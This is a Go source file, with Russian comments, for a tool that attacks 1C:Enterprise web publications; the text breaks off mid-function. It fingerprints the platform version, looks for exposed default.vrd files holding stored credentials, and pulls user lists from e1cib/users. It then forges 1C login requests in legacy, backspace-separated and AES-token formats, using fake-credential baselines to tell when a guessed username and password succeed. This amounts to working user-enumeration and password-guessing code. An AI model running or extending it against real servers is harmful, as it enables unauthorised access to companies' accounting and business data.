package main

import (
	"bufio"
	"bytes"
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"crypto/sha1"
	"crypto/sha256"
	"crypto/tls"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"flag"
	"fmt"
	"hash/crc32"
	"io"
	"log"
	"net/http"
	"net/url"
	"os"
	"os/signal"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
	"unicode"
)

// FIXED_IV используется для AES-CBC (для совместимости с 1С)
var FIXED_IV = []byte{157, 123, 154, 32, 105, 101, 187, 40, 6, 122, 72, 61, 178, 108, 113, 142}

const defaultUA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"

// ANSI-цвета; отключаются когда вывод не в терминал или установлен NO_COLOR.
var (
	clReset  = ""
	clBold   = ""
	clGreen  = ""
	clCyan   = ""
	clYellow = ""
	clGray   = ""
	clRed    = ""
)

func init() {
	if os.Getenv("NO_COLOR") != "" {
		return
	}
	fi, err := os.Stderr.Stat()
	if err == nil && fi.Mode()&os.ModeCharDevice != 0 {
		clReset = "\033[0m"
		clBold = "\033[1m"
		clGreen = "\033[32m"
		clCyan = "\033[36m"
		clYellow = "\033[33m"
		clGray = "\033[90m"
		clRed = "\033[31m"
	}
}

type job struct {
	username string
	password string
}

// ---------- HTTP ----------

type httpConfig struct {
	proxy   string
	timeout time.Duration
	retries int
	ua      string
}

var httpClient *http.Client
var httpCfg = httpConfig{timeout: 30 * time.Second, retries: 2, ua: defaultUA}

func setupHTTP() error {
	tr := &http.Transport{
		TLSClientConfig: &tls.Config{
			InsecureSkipVerify: true, //nolint: корпоративные серверы 1С используют самоподписанные сертификаты
			MinVersion:         tls.VersionTLS10,
		},
		TLSHandshakeTimeout: 15 * time.Second,
		MaxIdleConnsPerHost: 64,
	}
	if httpCfg.proxy != "" {
		pu, err := url.Parse(httpCfg.proxy)
		if err != nil {
			return fmt.Errorf("некорректный URL прокси: %w", err)
		}
		if pu.Host == "" {
			return fmt.Errorf("в URL прокси не указан хост: %s", httpCfg.proxy)
		}
		if strings.EqualFold(pu.Scheme, "socks5h") {
			pu.Scheme = "socks5"
		}
		switch strings.ToLower(pu.Scheme) {
		case "http", "https", "socks5":
		default:
			return fmt.Errorf("неподдерживаемая схема прокси %q (нужно http, https или socks5)", pu.Scheme)
		}
		tr.Proxy = http.ProxyURL(pu)
	}
	httpClient = &http.Client{Transport: tr, Timeout: httpCfg.timeout}
	return nil
}

type httpResult struct {
	Status    int
	Header    http.Header
	Body      []byte
	FinalURL  string
	Truncated bool
	Err       string
}

const maxResponseBody = 4 << 20

// doRequest выполняет запрос с ретраями на сетевых ошибках и 429/5xx.
// Возвращает последний результат; текст ошибки — в поле Err.
func doRequest(method, rawurl string, body []byte, contentType string, headers map[string]string) httpResult {
	return doRequestLimit(method, rawurl, body, contentType, headers, maxResponseBody)
}

// doRequestLimit — как doRequest, но с заданным лимитом тела ответа (для больших JS-файлов).
func doRequestLimit(method, rawurl string, body []byte, contentType string, headers map[string]string, maxBody int) httpResult {
	if maxBody <= 0 {
		maxBody = maxResponseBody
	}
	attempts := httpCfg.retries + 1
	if attempts < 1 {
		attempts = 1
	}
	var last httpResult
	for attempt := 0; attempt < attempts; attempt++ {
		if attempt > 0 {
			wait := time.Duration(attempt) * 700 * time.Millisecond
			if last.Status == http.StatusTooManyRequests || last.Status >= 500 {
				wait = time.Duration(attempt) * 2 * time.Second
			}
			time.Sleep(wait)
		}
		var rd io.Reader
		if body != nil {
			rd = bytes.NewReader(body)
		}
		req, err := http.NewRequest(method, rawurl, rd)
		if err != nil {
			return httpResult{Err: err.Error()}
		}
		req.Header.Set("User-Agent", httpCfg.ua)
		req.Header.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8")
		if contentType != "" {
			req.Header.Set("Content-Type", contentType)
		}
		for k, v := range headers {
			req.Header.Set(k, v)
		}
		resp, err := httpClient.Do(req)
		if err != nil {
			last = httpResult{Err: err.Error()}
			continue
		}
		data, rerr := io.ReadAll(io.LimitReader(resp.Body, int64(maxBody)+1))
		resp.Body.Close()
		if rerr != nil {
			last = httpResult{Status: resp.StatusCode, Header: resp.Header, Err: rerr.Error()}
			continue
		}
		truncated := len(data) > maxBody
		if truncated {
			data = data[:maxBody]
		}
		last = httpResult{
			Status:    resp.StatusCode,
			Header:    resp.Header,
			Body:      data,
			FinalURL:  resp.Request.URL.String(),
			Truncated: truncated,
		}
		if resp.StatusCode == 429 || resp.StatusCode == 502 || resp.StatusCode == 503 || resp.StatusCode == 504 {
			continue
		}
		return last
	}
	return last
}

// ---------- Токен 1С ----------

// pad выполняет PKCS#7 padding.
func pad(data []byte, blockSize int) []byte {
	padding := blockSize - len(data)%blockSize
	padText := bytes.Repeat([]byte{byte(padding)}, padding)
	return append(data, padText...)
}

// generateAuthToken создаёт токен аутентификации 1С.
func generateAuthToken(password, username string) (string, error) {
	token := []byte{0x01}

	randomBlock1 := make([]byte, 32)
	if _, err := rand.Read(randomBlock1); err != nil {
		return "", err
	}
	h1 := sha1.Sum([]byte(password))
	key1 := sha256.Sum256([]byte(base64.StdEncoding.EncodeToString(h1[:])))
	block1, err := aes.NewCipher(key1[:])
	if err != nil {
		return "", err
	}
	enc1 := make([]byte, len(pad(randomBlock1, aes.BlockSize)))
	cipher.NewCBCEncrypter(block1, FIXED_IV).CryptBlocks(enc1, pad(randomBlock1, aes.BlockSize))
	token = append(token, byte(len(enc1)))
	token = append(token, enc1...)

	randomBlock2 := make([]byte, 32)
	if _, err := rand.Read(randomBlock2); err != nil {
		return "", err
	}
	h2 := sha1.Sum([]byte(strings.ToUpper(password)))
	key2 := sha256.Sum256([]byte(base64.StdEncoding.EncodeToString(h2[:])))
	block2, err := aes.NewCipher(key2[:])
	if err != nil {
		return "", err
	}
	enc2 := make([]byte, len(pad(randomBlock2, aes.BlockSize)))
	cipher.NewCBCEncrypter(block2, FIXED_IV).CryptBlocks(enc2, pad(randomBlock2, aes.BlockSize))
	token = append(token, byte(len(enc2)))
	token = append(token, enc2...)

	usernameBytes := []byte(username)
	lenBuf := make([]byte, 4)
	binary.LittleEndian.PutUint32(lenBuf, uint32(len(usernameBytes)))
	token = append(token, lenBuf...)
	token = append(token, usernameBytes...)

	checksum := crc32.ChecksumIEEE(token)
	binary.LittleEndian.PutUint32(lenBuf, checksum)
	token = append(token, lenBuf...)

	return base64.StdEncoding.EncodeToString(token), nil
}

// ---------- Определение версии, локали, конечных точек ----------

var (
	verNum          = `(8\.[0-9]+\.[0-9]+\.[0-9]{2,5})`
	reVersionVar    = regexp.MustCompile(`(?i)\b(?:var|let|const)?\s*version\s*=\s*["']` + verNum + `["']`)
	reVersionSysver = regexp.MustCompile(`(?i)\bsysver\s*=\s*["']?` + verNum)
	reVersionKV     = regexp.MustCompile(`(?i)["']?version["']?\s*[:=]\s*["']?` + verNum)
	reVersionBare   = regexp.MustCompile(`\b` + verNum + `\b`)
	reLocaleCtx     = regexp.MustCompile(`(?i)(?:vl=|(?:href|src|action)\s*=\s*["'](?:[^"']*/)?|["'])([a-z]{2}_[a-z]{2})(?:/|["'?&#\s]|$)`)
	reLocalePath    = regexp.MustCompile(`(?i)/([a-z]{2}_[a-z]{2})/(?:e1cib|authform|mainform)`)
	reVersionStrict = regexp.MustCompile(`^[0-9]+(\.[0-9]+)+$`)
	reLocaleStrict  = regexp.MustCompile(`^[a-z]{2}_[A-Z]{2}$`)
	reErrorBody     = regexp.MustCompile(`(?i)(неверн|неправильн|ошибка\s+аутентификации|ошибка\s+входа|invalid\s+(password|credential|login|user)|incorrect\s+(password|login|user)|authentication\s+failed|login\s+failed|wrong\s+password|access\s+denied|заблокирован|превышено\s+число|too\s+many)`)
	reNoLicense     = regexp.MustCompile(`(?i)(лиценз|license)`)
	reVrdCreds      = regexp.MustCompile(`(?i)\b(?:Usr|Pwd)\s*=`)
)

func findVersion(body string) (string, string) {
	if m := reVersionVar.FindStringSubmatch(body); len(m) > 1 {
		return m[1], "var version"
	}
	if m := reVersionSysver.FindStringSubmatch(body); len(m) > 1 {
		return m[1], "sysver"
	}
	if m := reVersionKV.FindStringSubmatch(body); len(m) > 1 {
		return m[1], "version"
	}
	if m := reVersionBare.FindStringSubmatch(body); len(m) > 1 {
		return m[1], "8.x.x.x"
	}
	return "", ""
}

func normalizeLocale(s string) string {
	parts := strings.Split(strings.ToLower(strings.TrimSpace(s)), "_")
	if len(parts) != 2 || len(parts[0]) != 2 || len(parts[1]) != 2 {
		return ""
	}
	for _, p := range parts {
		for _, r := range p {
			if r < 'a' || r > 'z' {
				return ""
			}
		}
	}
	return parts[0] + "_" + strings.ToUpper(parts[1])
}

func isLocaleSegment(s string) bool {
	return normalizeLocale(s) != ""
}

func findLocales(body string) []string {
	var out []string
	seen := map[string]bool{}
	collect := func(re *regexp.Regexp) {
		for _, m := range re.FindAllStringSubmatch(body, -1) {
			if len(m) < 2 {
				continue
			}
			l := normalizeLocale(m[1])
			if l != "" && !seen[l] {
				seen[l] = true
				out = append(out, l)
			}
		}
	}
	collect(reLocalePath)
	collect(reLocaleCtx)
	return out
}

// normalizeURL приводит URL публикации к каноническому виду:
// убирает хвостовой слэш, /index.html, /e1cib/..., якорь и query,
// и отдельно возвращает корень публикации (без сегмента локали, если он есть).
func normalizeURL(raw string) (given, root, localeIn string, err error) {
	s := strings.TrimSpace(raw)
	if s == "" {
		return "", "", "", fmt.Errorf("пустой URL")
	}
	if !strings.Contains(s, "://") {
		s = "https://" + s
	}
	u, perr := url.Parse(s)
	if perr != nil {
		return "", "", "", fmt.Errorf("некорректный URL: %w", perr)
	}
	if u.Host == "" {
		return "", "", "", fmt.Errorf("в URL не указан хост")
	}
	if u.Scheme != "http" && u.Scheme != "https" {
		return "", "", "", fmt.Errorf("поддерживаются только http/https, получено %q", u.Scheme)
	}
	u.Fragment = ""
	u.RawQuery = ""
	p := strings.TrimRight(u.Path, "/")
	low := strings.ToLower(p)
	for _, suf := range []string{"/index.html", "/index.htm", "/default.htm", "/authform.html", "/mainform.html"} {
		if strings.HasSuffix(low, suf) {
			p = p[:len(p)-len(suf)]
			break
		}
	}
	if i := strings.Index(strings.ToLower(p), "/e1cib"); i >= 0 {
		p = p[:i]
	}
	p = strings.TrimRight(p, "/")
	var segs []string
	if p != "" {
		segs = strings.Split(strings.Trim(p, "/"), "/")
	}
	rootSegs := segs
	if len(segs) > 0 && isLocaleSegment(segs[len(segs)-1]) {
		localeIn = normalizeLocale(segs[len(segs)-1])
		rootSegs = segs[:len(segs)-1]
	}
	host := u.Scheme + "://" + u.Host
	return host + joinSegs(segs), host + joinSegs(rootSegs), localeIn, nil
}

func joinSegs(segs []string) string {
	if len(segs) == 0 {
		return ""
	}
	return "/" + strings.Join(segs, "/")
}

func lastSegment(raw string) string {
	u, err := url.Parse(raw)
	if err != nil {
		return ""
	}
	p := strings.TrimRight(u.Path, "/")
	if i := strings.LastIndex(p, "/"); i >= 0 {
		return p[i+1:]
	}
	return p
}

type probeResult struct {
	URL         string
	Status      int
	FinalURL    string
	ContentType string
	Size        int
	Body        string
	Err         string
}

func probePage(u string) probeResult {
	r := doRequest("GET", u, nil, "", nil)
	ct := ""
	if r.Header != nil {
		ct = r.Header.Get("Content-Type")
	}
	return probeResult{
		URL:         u,
		Status:      r.Status,
		FinalURL:    r.FinalURL,
		ContentType: ct,
		Size:        len(r.Body),
		Body:        string(r.Body),
		Err:         r.Err,
	}
}

type discovery struct {
	GivenURL        string
	RootURL         string
	Version         string
	VersionFrom     string
	Locale          string
	LocaleFrom      string
	Locales         []string
	Probes          []probeResult
	DefaultVRD      bool
	LoginCandidates []string
	UsersCandidates []string
	Notes           []string
}

func (d *discovery) addNote(format string, args ...any) {
	s := fmt.Sprintf(format, args...)
	for _, n := range d.Notes {
		if n == s {
			return
		}
	}
	d.Notes = append(d.Notes, s)
}

func (d *discovery) addLocale(l string) {
	l = normalizeLocale(l)
	if l == "" {
		return
	}
	for _, x := range d.Locales {
		if strings.EqualFold(x, l) {
			return
		}
	}
	d.Locales = append(d.Locales, l)
}

func (d *discovery) candidateLocales() []string {
	var out []string
	add := func(l string) {
		l = normalizeLocale(l)
		if l == "" {
			return
		}
		for _, x := range out {
			if strings.EqualFold(x, l) {
				return
			}
		}
		out = append(out, l)
	}
	if d.Locale != "" {
		add(d.Locale)
	}
	for _, l := range d.Locales {
		add(l)
	}
	add("ru_RU")
	add("en_US")
	return out
}

func buildEndpointCandidates(kind, given, root string, d *discovery) []string {
	var out []string
	add := func(u string) {
		if u == "" {
			return
		}
		for _, x := range out {
			if x == u {
				return
			}
		}
		out = append(out, u)
	}
	locales := d.candidateLocales()
	bases := []string{given}
	if root != given {
		bases = append(bases, root)
	}
	for _, b := range bases {
		if isLocaleSegment(lastSegment(b)) {
			add(b + "/e1cib/" + kind)
			continue
		}
		for _, l := range locales {
			add(b + "/" + l + "/e1cib/" + kind)
		}
		add(b + "/e1cib/" + kind)
	}
	return out
}

// discover ищет версию 1С, локаль публикации и рабочие URL e1cib/*.
func discover(given, root, localeIn string) *discovery {
	d := &discovery{GivenURL: given, RootURL: root}
	if localeIn != "" {
		d.Locale = localeIn
		d.LocaleFrom = "из URL"
		d.addLocale(localeIn)
	}

	looksLike1C := func(body string) bool {
		low := strings.ToLower(body)
		return strings.Contains(low, "e1cib") || strings.Contains(low, "v8.1c.ru") ||
			strings.Contains(low, "authform") || strings.Contains(low, "mainform") ||
			strings.Contains(low, "1cv8") || strings.Contains(low, "1с")
	}

	probe := func(u string) probeResult {
		pr := probePage(u)
		d.Probes = append(d.Probes, pr)
		if pr.Err != "" {
			return pr
		}
		if pr.Status == 401 || pr.Status == 403 {
			d.addNote("%s вернул HTTP %d — корень закрыт авторизацией веб-сервера (Basic) или WAF", u, pr.Status)
			return pr
		}
		if pr.Status != 200 {
			return pr
		}
		low := strings.ToLower(pr.Body)
		if strings.Contains(low, "just a moment") || strings.Contains(low, "captcha") ||
			strings.Contains(low, "cf-browser-verification") || strings.Contains(low, "challenge-platform") {
			d.addNote("%s: ответ похож на страницу защиты/WAF (captcha/challenge), а не на 1С", u)
			return pr
		}
		for _, l := range findLocales(pr.Body) {
			d.addLocale(l)
			if d.Locale == "" {
				d.Locale = l
				d.LocaleFrom = "со страницы " + u
			}
		}
		if v, how := findVersion(pr.Body); v != "" {
			if d.Version == "" {
				d.Version = v
				d.VersionFrom = fmt.Sprintf("%s (%s)", u, how)
			}
		}
		return pr
	}

	roots := []string{root}
	if given != root {
		roots = append(roots, given)
	}

	// 1) Корень публикации (и URL как его дал пользователь, если он содержит локаль).
	for _, r := range roots {
		pr := probe(r + "/")
		if pr.Err == "" && pr.Status == 200 && !looksLike1C(pr.Body) {
			ct := pr.ContentType
			if ct == "" {
				ct = "без Content-Type"
			}
			d.addNote("%s/ вернул HTTP 200 (%s), но в ответе нет признаков 1С (e1cib, v8.1c.ru, authform) — возможно, это другой сайт/страница входа", r, ct)
		}
		if d.Version != "" {
			break
		}
	}

	// 2) Если версии нет на корне — пробуем страницы входа и локали.
	if d.Version == "" {
		var extra []string
		seen := map[string]bool{}
		addExtra := func(u string) {
			if u == "" || seen[u] {
				return
			}
			seen[u] = true
			extra = append(extra, u)
		}
		for _, r := range roots {
			addExtra(r + "/authform.html")
			addExtra(r + "/mainform.html")
			for _, l := range d.candidateLocales() {
				addExtra(r + "/" + l + "/")
			}
		}
		for _, u := range extra {
			probe(u)
			if d.Version != "" {
				break
			}
		}
	}

	// 3) Локаль не нашли, но версия есть — проверим стандартные языковые разделы.
	if d.Version != "" && d.Locale == "" {
		for _, l := range []string{"ru_RU", "en_US"} {
			u := root + "/" + l + "/"
			pr := probe(u)
			if pr.Err == "" && pr.Status == 200 && looksLike1C(pr.Body) {
				d.Locale = l
				d.LocaleFrom = "доступен раздел " + u
				d.addLocale(l)
				break
			}
		}
	}

	// 4) default.vrd (иногда отдаётся без авторизации).
	if r := doRequest("GET", root+"/default.vrd", nil, "", nil); r.Err == "" && r.Status == 200 && strings.Contains(string(r.Body), "<point") {
		d.DefaultVRD = true
		d.addNote("default.vrd доступен без авторизации (%s/default.vrd) — возможна утечка параметров публикации", root)
		if reVrdCreds.Match(r.Body) {
			d.addNote("в default.vrd указаны Usr=/Pwd= информационной базы")
		}
	}

	d.LoginCandidates = buildEndpointCandidates("login", given, root, d)
	d.UsersCandidates = buildEndpointCandidates("users", given, root, d)
	return d
}

// ---------- Пользователи ----------

func parseUsers(body string) ([]string, int) {
	// 1С отдаёт список с UTF-8 BOM; BOM-байт сам по себе не является пользователем
	body = strings.ReplaceAll(body, "\ufeff", "")
	text := strings.ReplaceAll(body, "\r\n", "\n")
	text = strings.ReplaceAll(text, "\r", "\n")
	rawLines := 0
	var users []string
	seen := map[string]bool{}
	for _, line := range strings.Split(text, "\n") {
		if strings.TrimSpace(line) != "" {
			rawLines++
		}
		line = strings.Map(func(r rune) rune {
			if unicode.IsControl(r) || !unicode.IsPrint(r) {
				return -1
			}
			return r
		}, line)
		line = strings.TrimSpace(line)
		if line == "" || seen[line] {
			continue
		}
		seen[line] = true
		users = append(users, line)
	}
	return users, rawLines
}

type usersResult struct {
	Users     []string
	UsedURL   string
	RawLines  int
	RawBytes  int
	Truncated bool
}

// fetchUsers пробует кандидатов URL списка пользователей и возвращает первый рабочий.
func fetchUsers(d *discovery) (usersResult, error) {
	var errs []string
	for _, u := range d.UsersCandidates {
		r := doRequest("GET", u, nil, "", nil)
		if r.Err != "" {
			errs = append(errs, fmt.Sprintf("%s: %s", u, r.Err))
			continue
		}
		if r.Status != 200 {
			errs = append(errs, fmt.Sprintf("%s: HTTP %d", u, r.Status))
			continue
		}
		low := strings.ToLower(string(r.Body))
		if strings.Contains(low, "<html") || strings.Contains(low, "<!doctype") {
			errs = append(errs, fmt.Sprintf("%s: HTTP 200, но вернулся HTML вместо списка", u))
			continue
		}
		parsed, rawLines := parseUsers(string(r.Body))
		if len(parsed) == 0 {
			errs = append(errs, fmt.Sprintf("%s: пустой список", u))
			continue
		}
		return usersResult{
			Users:     parsed,
			UsedURL:   u,
			RawLines:  rawLines,
			RawBytes:  len(r.Body),
			Truncated: r.Truncated,
		}, nil
	}
	return usersResult{}, fmt.Errorf("рабочий URL не найден (%s)", strings.Join(errs, "; "))
}

// ---------- Логин ----------

type loginProtocol int

const (
	protoAuto loginProtocol = iota
	protoLegacy
	protoBS
	protoToken
)

func (p loginProtocol) String() string {
	switch p {
	case protoLegacy:
		return "legacy"
	case protoBS:
		return "bs"
	case protoToken:
		return "token"
	default:
		return "auto"
	}
}

func parseProtocol(s string) (loginProtocol, error) {
	switch strings.ToLower(strings.TrimSpace(s)) {
	case "", "auto":
		return protoAuto, nil
	case "legacy", "plain", "base64", "colon":
		return protoLegacy, nil
	case "bs", "legacy-bs", "legacy_bs", "08", "backspace":
		return protoBS, nil
	case "token", "aes", "json":
		return protoToken, nil
	default:
		return protoAuto, fmt.Errorf("неизвестный протокол %q (допустимо: auto, legacy, bs, token)", s)
	}
}

// preferredProtocol — эвристика по версии платформы, если JS цели не удалось разобрать.
// ~8.2–8.3.13: cred=base64("user:password") в query;
// 8.3.14–8.3.21: cred=base64("user\x08password") в query (0x08 — разделитель, версия 8.3.17 проверена);
// 8.3.22+: AES-токен в JSON-теле {"cred": ...} (версия 8.3.27 проверена).
func preferredProtocol(version string) loginProtocol {
	parts := strings.Split(version, ".")
	if len(parts) >= 3 {
		maj, e1 := strconv.Atoi(parts[0])
		min, e2 := strconv.Atoi(parts[1])
		pat, e3 := strconv.Atoi(parts[2])
		if e1 == nil && e2 == nil && e3 == nil {
			if maj > 8 || (maj == 8 && min > 3) {
				return protoToken
			}
			if maj == 8 && min == 3 && pat >= 22 {
				return protoToken
			}
			if maj == 8 && min == 3 && pat >= 14 {
				return protoBS
			}
			return protoLegacy
		}
	}
	return protoToken
}

// clientID — значение параметра clnId, который веб-клиент 1С всегда добавляет к
// запросу входа (на 8.3.17 без clnId сервер отвечает 400 Bad request даже на верный пароль).
var clientID = newUUID()

func newUUID() string {
	var b [16]byte
	if _, err := rand.Read(b[:]); err != nil {
		return "00000000-0000-4000-8000-000000000000"
	}
	b[6] = (b[6] & 0x0f) | 0x40
	b[8] = (b[8] & 0x3f) | 0x80
	return fmt.Sprintf("%08x-%04x-%04x-%04x-%012x",
		binary.BigEndian.Uint32(b[0:4]), binary.BigEndian.Uint16(b[4:6]),
		binary.BigEndian.Uint16(b[6:8]), binary.BigEndian.Uint16(b[8:10]), b[10:16])
}

// loginAttempt формирует запрос входа выбранным протоколом.
// legacy: cred=base64(user:password) в query, пустое тело;
// bs:     cred=base64(user+0x08+password) в query, пустое тело (8.3.14–8.3.21);
// token:  AES-токен в JSON {"cred": ...} (8.3.22+).
// Во все запросы добавляется clnId (как делает веб-клиент).
func loginAttempt(proto loginProtocol, loginURL, version, locale, username, password string) httpResult {
	if proto == protoLegacy || proto == protoBS {
		u := loginURL + "?version=" + url.QueryEscape(version)
		if locale != "" {
			u += "&vl=" + url.QueryEscape(locale)
		}
		sep := ":"
		if proto == protoBS {
			sep = "\x08"
		}
		cred := base64.StdEncoding.EncodeToString([]byte(username + sep + password))
		u += "&cred=" + url.QueryEscape(cred) + "&clnId=" + clientID
		return doRequest("POST", u, []byte{}, "application/json; charset=utf-8", map[string]string{"Accept": "application/json"})
	}
	token, err := generateAuthToken(password, username)
	if err != nil {
		return httpResult{Err: err.Error()}
	}
	u := loginURL + "?version=" + url.QueryEscape(version)
	if locale != "" {
		u += "&vl=" + url.QueryEscape(locale)
	}
	u += "&clnId=" + clientID
	payload, _ := json.Marshal(map[string]string{"cred": token})
	return doRequest("POST", u, payload, "application/json", map[string]string{"Accept": "application/json"})
}

// protocolScore оценивает, принял ли сервер формат запроса:
// 2 — ответ обработчика аутентификации, 0 — формат отклонён (400/HTML), -1 — нет endpoint/сеть.
func protocolScore(r httpResult) int {
	if r.Err != "" {
		return -1
	}
	switch r.Status {
	case 404, 405, 411, 415:
		return -1
	case 400:
		if reNoLicense.Match(r.Body) {
			return 2
		}
		return 0
	case 200:
		if looksLikeHTML(r) {
			return 0
		}
		return 2
	}
	if r.Status >= 500 {
		return 1
	}
	return 2
}

type respSig struct {
	Status   int
	BodyHash string
	Cookies  string
}

func bodyFingerprint(b []byte) string {
	s := strings.ToLower(string(bytes.TrimSpace(b)))
	var sb strings.Builder
	for _, r := range s {
		if (r >= '0' && r <= '9') || unicode.IsSpace(r) {
			continue
		}
		sb.WriteRune(r)
	}
	h := sha256.Sum256([]byte(sb.String()))
	return hex.EncodeToString(h[:8])
}

func makeSig(r httpResult) respSig {
	var names []string
	if r.Header != nil {
		for _, c := range r.Header.Values("Set-Cookie") {
			if i := strings.Index(c, "="); i > 0 {
				names = append(names, strings.TrimSpace(c[:i]))
			}
		}
	}
	sort.Strings(names)
	return respSig{
		Status:   r.Status,
		BodyHash: bodyFingerprint(r.Body),
		Cookies:  strings.Join(names, ","),
	}
}

func looksLikeHTML(r httpResult) bool {
	if r.Header != nil {
		if strings.Contains(strings.ToLower(r.Header.Get("Content-Type")), "text/html") {
			return true
		}
	}
	b := bytes.ToLower(bytes.TrimSpace(r.Body))
	n := len(b)
	if n > 200 {
		n = 200
	}
	head := b[:n]
	return bytes.HasPrefix(head, []byte("<!doctype html")) || bytes.Contains(head, []byte("<html"))
}

type calibration struct {
	LoginURL    string
	Proto       loginProtocol
	Baseline    respSig
	HasBaseline bool
	Warning     string
}

// calibrate выбирает рабочий URL входа и протокол cred. detected — протокол,
// определённый по JS цели (если удалось); forced — -proto.
func calibrate(d *discovery, version, locale string, forced, detected loginProtocol) (calibration, error) {
	var cal calibration
	rnd := make([]byte, 12)
	if _, err := rand.Read(rnd); err != nil {
		return cal, err
	}
	fakeUser := "wb1c_probe_" + hex.EncodeToString(rnd[:4])
	fakePass := "wb1c_probe_" + hex.EncodeToString(rnd[4:8])

	allProtos := []loginProtocol{protoLegacy, protoBS, protoToken}
	protos := allProtos
	if forced != protoAuto {
		protos = []loginProtocol{forced}
	} else if detected != protoAuto {
		// определённый по JS протокол — первым, остальные как запасные
		protos = []loginProtocol{detected}
		for _, p := range allProtos {
			if p != detected {
				protos = append(protos, p)
			}
		}
	}

	type candResult struct {
		url   string
		proto loginProtocol
		r     httpResult
		score int
	}
	var all []candResult
	var errs []string
	for _, cand := range d.LoginCandidates {
		var valid []candResult
		for _, proto := range protos {
			r := loginAttempt(proto, cand, version, locale, fakeUser, fakePass)
			if r.Err != "" {
				errs = append(errs, fmt.Sprintf("%s [%s]: %s", cand, proto, r.Err))
				continue
			}
			sc := protocolScore(r)
			cr := candResult{cand, proto, r, sc}
			all = append(all, cr)
			if sc >= 2 {
				valid = append(valid, cr)
			}
		}
		if len(valid) == 0 {
			continue
		}
		chosen := valid[0]
		if len(valid) > 1 {
			pref := preferredProtocol(version)
			if detected != protoAuto {
				pref = detected
			}
			for _, v := range valid {
				if v.proto == pref {
					chosen = v
					break
				}
			}
		}
		return calibration{
			LoginURL:    chosen.url,
			Proto:       chosen.proto,
			Baseline:    makeSig(chosen.r),
			HasBaseline: true,
		}, nil
	}

	// Ни один URL/протокол не дал явного ответа аутентификации — берём лучший не-сетевой ответ.
	var fallback *candResult
	for i := range all {
		if all[i].score >= 0 && (fallback == nil || all[i].score > fallback.score) {
			cp := all[i]
			fallback = &cp
		}
	}
	if fallback == nil {
		return cal, fmt.Errorf("не удалось подключиться ни к одному URL входа (%s): %s",
			strings.Join(d.LoginCandidates, ", "), strings.Join(errs, "; "))
	}
	cal.LoginURL = fallback.url
	cal.Proto = fallback.proto
	cal.Baseline = makeSig(fallback.r)
	cal.HasBaseline = true
	cal.Warning = fmt.Sprintf("ни один URL/протокол входа не дал ожидаемого ответа (%s); используется %s [%s] (HTTP %d)",
		strings.Join(errs, "; "), fallback.url, fallback.proto, fallback.r.Status)
	return cal, nil
}

var reServerDescr = regexp.MustCompile(`"(?:descr|error|message)"\s*:\s*"((?:[^"\\]|\\.)*)"`)

// serverDescr достаёт человекочитаемое описание ошибки из JSON-ответа 1С.
func serverDescr(body []byte) string {
	m := reServerDescr.FindSubmatch(body)
	if len(m) < 2 {
		return ""
	}
	s := string(m[1])
	if u, err := strconv.Unquote(`"` + s + `"`); err == nil {
		s = u
	}
	s = strings.TrimSpace(strings.ReplaceAll(s, "\n", " "))
	if r := []rune(s); len(r) > 120 {
		s = string(r[:120]) + "…"
	}
	return s
}

func isLoginSuccess(r httpResult, cal calibration) bool {
	if r.Err != "" || r.Status != 200 {
		return false
	}
	if cal.HasBaseline {
		sig := makeSig(r)
		if sig == cal.Baseline {
			return false
		}
		if cal.Baseline.Status == 200 && reErrorBody.Match(r.Body) {
			return false
		}
		return true
	}
	return !reErrorBody.Match(r.Body)
}

// logout завершает сессию, чтобы не занимать лицензию 1С (best-effort).
func logout(loginURL string, r httpResult) {
	if !strings.HasSuffix(loginURL, "/login") {
		return
	}
	lo := strings.TrimSuffix(loginURL, "/login") + "/logout"
	headers := map[string]string{}
	if r.Header != nil {
		if sc := r.Header.Values("Set-Cookie"); len(sc) > 0 {
			headers["Cookie"] = strings.Split(sc[0], ";")[0]
		}
		// 1С 8.3.14+ возвращает идентификатор сессии в заголовке vrs-session, а не в cookie
		if sid := r.Header.Get("vrs-session"); sid != "" {
			headers["vrs-session"] = sid
		}
	}
	doRequest("POST", lo, []byte(`{"root":{}}`), "application/json", headers)
}

// ---------- Определение формата cred по JS веб-клиента ----------

// detectProtoFromJS определяет формат cred по исходнику JS веб-клиента:
// если рядом с "e1cib/login" есть &cred= — cred в query ("\b" → bs, иначе legacy);
// если &cred= нет, а есть JSON.stringify({cred: ...}) — токен в теле (token).
func detectProtoFromJS(body []byte) loginProtocol {
	key := []byte("e1cib/login")
	bs1 := []byte{34, 92, 98, 34}          // "\b"
	bs2 := []byte{34, 92, 92, 98, 34}      // "\\b"
	bs3 := []byte{34, 92, 120, 48, 56, 34} // "\x08"
	sawLogin := false
	for off := 0; ; {
		rel := bytes.Index(body[off:], key)
		if rel < 0 {
			break
		}
		idx := off + rel
		off = idx + len(key)
		sawLogin = true
		lo := idx - 1500
		if lo < 0 {
			lo = 0
		}
		hi := idx + 3000
		if hi > len(body) {
			hi = len(body)
		}
		w := body[lo:hi]
		if bytes.Contains(w, []byte("&cred=")) {
			if bytes.Contains(w, bs1) || bytes.Contains(w, bs2) || bytes.Contains(w, bs3) {
				return protoBS
			}
			return protoLegacy
		}
	}
	if sawLogin && (bytes.Contains(body, []byte("JSON.stringify({cred")) ||
		(bytes.Contains(body, []byte("JSON.stringify")) && bytes.Contains(body, []byte("{cred:")))) {
		return protoToken
	}
	return protoAuto
}

var reScriptSrc = regexp.MustCompile(`(?i)(?:src|href)\s*=\s*["']([^"']+\.js(?:\?[^"']*)?)["']`)

// detectLoginProto пытается скачать JS веб-клиента цели и определить формат cred.
// Возвращает protoAuto, если JS недоступен или формат не распознан.
func detectLoginProto(d *discovery, version string) loginProtocol {
	var jsURLs []string
	seen := map[string]bool{}
	addRef := func(base, ref string) {
		ref = strings.TrimSpace(ref)
		if ref == "" || strings.HasPrefix(strings.ToLower(ref), "data:") {
			return
		}
		bu, err := url.Parse(base)
		if err != nil {
			return
		}
		ru, err := url.Parse(ref)
		if err != nil {
			return
		}
		abs := bu.ResolveReference(ru).String()
		abs = strings.Split(abs, "#")[0]
		if seen[abs] {
			return
		}
		seen[abs] = true
		jsURLs = append(jsURLs, abs)
	}
	// 1) скрипты со страниц, которые уже скачаны при discovery
	for _, pr := range d.Probes {
